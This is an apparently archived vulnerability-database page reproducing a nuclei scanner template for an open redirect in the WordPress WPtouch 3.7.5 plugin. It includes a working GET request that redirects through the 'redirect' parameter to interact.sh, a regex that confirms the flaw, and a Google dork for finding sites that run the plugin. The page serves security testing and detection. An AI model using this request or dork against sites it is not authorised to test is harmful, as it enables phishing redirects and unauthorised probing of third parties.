---
title: 'wp-touch-redirect: WordPress WPtouch 3.7.5 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: bravenewcode
product: WordPress WPtouch
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-touch-redirect.yaml
biupoc_url: https://poc.biu.life/ti/YhWE4vy5weicHLJiG2Q1u7on-mEBLw1m9LF-AW2vYuAevcVFH4iOjM1tlOpoTU3cR_pXffIUXKWebE7YhRa5JscJ047N0aSigJk
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch/wptouch-37-open-redirect
- https://vulners.com/packetstorm/PACKETSTORM:170568
- https://wpscan.com/vulnerability/c07d7717-941c-4952-b4d8-2a54a3eeb95f/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch
- https://github.com/wp-plugins/wptouch
- https://really-simple-ssl.com/component/wptouch-make-your-wordpress-website-mobile-friendly/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wptouch-open-redirect-3-4-9
---

# wp-touch-redirect: WordPress WPtouch 3.7.5 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YhWE4vy5weicHLJiG2Q1u7on-mEBLw1m9LF-AW2vYuAevcVFH4iOjM1tlOpoTU3cR_pXffIUXKWebE7YhRa5JscJ047N0aSigJk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress WPtouch
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress WPtouch 3.7.5 is affected by an Open Redirect issue.

## PoC

```yaml
id: wp-touch-redirect

info:
  name: WordPress WPtouch 3.7.5 - Open Redirect
  author: r3Y3r53
  severity: medium
  description: |
    WordPress WPtouch 3.7.5 is affected by an Open Redirect issue.
  reference:
    - https://packetstormsecurity.com/files/170568/WordPress-WPtouch-3.7.5-Open-Redirection.html
  classification:
    cpe: cpe:2.3:a:bravenewcode:wptouch:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: bravenewcode
    product: wptouch
    google-query: "inurl:/wp-content/plugins/wptouch"
  tags: wp-plugin,wp,packetstorm,wptouch,unauth,redirect,wordpress,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?wptouch_switch=desktop&redirect=http://interact.sh"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$'
# digest: 4a0a0047304502201a55065ce0dd2682316de9eff5a3d2228cd39c78b30cfe7e2c4761e83456675c022100b23a40fae62462a683f58f8b47b930f97337234a684709e418577b507ab1ae73:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-touch-redirect-wordpress-wptouch-3-7-5-open-redirect.yaml`](../../pocs/2025/2025_wp-touch-redirect-wordpress-wptouch-3-7-5-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-touch-redirect.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch/wptouch-37-open-redirect
- https://vulners.com/packetstorm/PACKETSTORM:170568
- https://wpscan.com/vulnerability/c07d7717-941c-4952-b4d8-2a54a3eeb95f/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch
- https://github.com/wp-plugins/wptouch
- https://really-simple-ssl.com/component/wptouch-make-your-wordpress-website-mobile-friendly/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-wptouch-open-redirect-3-4-9
